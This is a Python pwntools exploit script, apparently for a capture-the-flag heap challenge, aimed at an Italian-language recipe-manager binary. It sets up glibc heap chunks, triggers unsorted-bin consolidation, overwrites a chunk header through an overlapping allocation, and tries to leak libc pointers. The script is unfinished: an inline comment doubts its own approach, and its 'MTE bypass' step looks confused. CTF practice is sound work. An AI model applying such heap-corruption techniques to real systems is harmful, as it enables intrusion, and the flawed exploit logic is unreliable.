#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./ricettoni', checksec=False)
context.log_level = 'info'

def solve():
    if args.LOCAL:
        p = process(['./ld-linux-x86-64.so.2', './ricettoni'], env={"LD_PRELOAD": "./libc.so.6"})
        libc = ELF('./libc.so.6', checksec=False)
    else:
        p = remote("localhost", 38001)
        libc = ELF('./libc.so.6', checksec=False) # Assuming provided libc

    def add(size, data):
        p.sendlineafter(b"Scegli un'opzione: ", b"1")
        p.sendlineafter(b"Inserisci la lunghezza della ricetta: ", str(size).encode())
        p.sendafter(b"Inserisci la ricetta: ", data)

    def view(idx):
        p.sendlineafter(b"Scegli un'opzione: ", b"2")
        p.sendlineafter(b"Inserisci l'indice della ricetta da visualizzare: ", str(idx).encode())
        p.recvuntil(b"Ricetta: ")
        return p.recvline(keepends=False)

    def delete(idx):
        p.sendlineafter(b"Scegli un'opzione: ", b"3")
        p.sendlineafter(b"Inserisci l'indice della ricetta da eliminare: ", str(idx).encode())

    log.info("1. Setup Heap Layout...")
    add(0x420, b"A"*0x420)  # idx 0
    add(0x500, b"B"*0x500)  # idx 1
    add(0x18, b"G"*0x18)    # idx 2 (Guard)
    
    log.info("2. Trigger Unsorted Bin...")
    delete(1) # Free B
    delete(0) # Free A (Consolidate with B)
    
    log.info("3. Bypass MTE on B...")
    payload  = b"X" * 0x418
    payload += p64(0)          # B prev_size
    payload += p64(0x511)      # B original size
    payload += p64(0)          # fd (we don't want to corrupt libc pointers yet)
    payload += p64(0)          # bk
    payload += p64(0) * 2      # padding
    payload += p64(0)          # MTE tag = 0
    
    add(0x450, payload)        # idx 3 (Overwrites A and reaches B's header)
    
    # Wait, when we allocate Overwriter, it takes space from the coalesced chunk.
    # The remainder of the coalesced chunk becomes a new Unsorted Bin chunk.
    # If B's size is 0x511, and Overwriter is 0x460 (0x450 + 0x10), 
    # B's header is perfectly preserved, BUT the libc pointers (fd, bk) will be pushed down!
    # Let's see what view(1) gives us.
    
    log.info("4. Leaking from B...")
    leak = view(1)
    print(f"Leak: {leak}")

    p.interactive()

if __name__ == "__main__":
    solve()